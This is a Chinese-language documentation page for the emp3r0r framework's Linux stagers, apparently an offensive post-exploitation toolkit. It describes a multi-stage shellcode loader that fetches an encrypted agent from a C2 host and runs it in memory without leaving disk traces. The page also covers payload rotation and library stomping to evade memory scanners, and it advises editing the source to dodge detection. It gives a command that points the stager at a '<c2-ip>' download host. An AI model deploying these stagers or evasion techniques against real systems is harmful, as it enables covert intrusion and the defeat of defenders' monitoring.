# Linux Stager

emp3r0r 为 Linux 提供了两种类型的 stager：标准的 `stager` 模块和高级的 `shellcode_stager` 模块。

> [!IMPORTANT]
> **推荐方法**：`shellcode_stager` 是在 Linux 目标上运行 emp3r0r 的**强烈推荐**方式。它通过将 agent 完全加载到共享内存中，避免留下磁盘痕迹，提供了卓越的隐蔽性。
>
> **操作安全 (OpSec)**：强烈建议用户在编译前**修改 stager 源代码**（位于 `core/modules/stager/` 和 `core/modules/shellcode_stager/`）。自定义代码有助于规避静态检测和行为分析。


## Shellcode Stager (`shellcode_stager`)

`shellcode_stager` 模块是一个高级多阶段 stager，它可以直接从内存加载 agent payload，类似于 Windows 上的 sRDI (Shellcode Reflective DLL Injection)。这种技术避免了将 agent 二进制文件写入磁盘，显著提高了隐蔽性。

### 特性

- **真正的多阶段架构**：
  - **Stage 0 (`stager.bin`)**：微型下载器（仅保留网络与内存分配相关 syscall）。
  - **Stage 1 (`loader.bin`)**：反射式加载器（包含 AES、DEFLATE、ELF 运行逻辑）。
- **内存加载**：直接从内存加载 ELF 二进制文件 (类似于 sRDI)。
- **加密与压缩**：Stage 1 负责 AES-CTR 解密与 DEFLATE 解压。
- **多种协议**：支持 HTTP、TCP 和 UDP 协议进行 payload 投递。
- **共享内存执行**：在共享内存空间中执行 agent，允许 stager 管理 agent 的生命周期（例如挂起和恢复）。
- **自挂起与 Payload 旋转**：agent 可以自行挂起并通知 stager 在空闲时使用新的 XOR 密钥重新加密（旋转）内存中的 payload，通过周期性旋转来规避内存扫描。
- **库覆盖 (Library Stomping)**：可以覆盖内存中现有的系统库来托管 agent/模块，完成后恢复原始映射。

### 运行流程

1. Stage 0 从监听器下载组合后的 blob 到单个可执行 `mmap` 缓冲区。
2. Stage 0 跳转到 blob 起始地址，并向 Stage 1 传递 `(base_addr, total_size)`。
3. Stage 1 使用 `STAGE1_SIZE` 计算附加 payload 的偏移。
4. Stage 1 在内存中完成解密与解压，然后 fork 并反射执行 Go ELF。

### 配置

在 emp3r0r 控制台中使用 `shellcode_stager` 模块。

#### 选项

| 选项            | 描述                                      | 默认值 |
| :-------------- | :---------------------------------------- | :----- |
| `LISTENER_TYPE` | 监听器协议类型: `HTTP`, `TCP`, 或 `UDP`。 | `HTTP` |
| `DOWNLOAD_HOST` | 下载 payload 的主机。                     |        |
| `DOWNLOAD_PORT` | 下载 payload 的端口。                     | `8000` |
| `DOWNLOAD_PATH` | 下载 payload 的路径 (仅限 HTTP)。         | `/`    |
| `DOWNLOAD_KEY`  | 解密 payload 的密钥。                     |        |

### 使用方法

1.  **启动监听器**：确保监听器提供 `loader.bin + 加密/压缩后的 agent payload`。
2.  **配置 Stager**：
    ```bash
    shellcode_stager --DOWNLOAD_HOST <c2-ip> --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
    ```
3.  **部署**：该模块将生成一个 shellcode payload，您可以将其注入或在目标上执行。

> [!NOTE]
> `shellcode_stager` 现在会生成两个构建产物：`stager.bin`（Stage 0）和 `loader.bin`（Stage 1）。

## 手动编译

您也可以从位于 `core/modules/stager/` 和 `core/modules/shellcode_stager/` 的源代码手动编译 stager。

```bash
cd core/modules/stager
# 如果需要，编辑 stager.c 以设置宏，或通过 make 传递
make stager_so
```
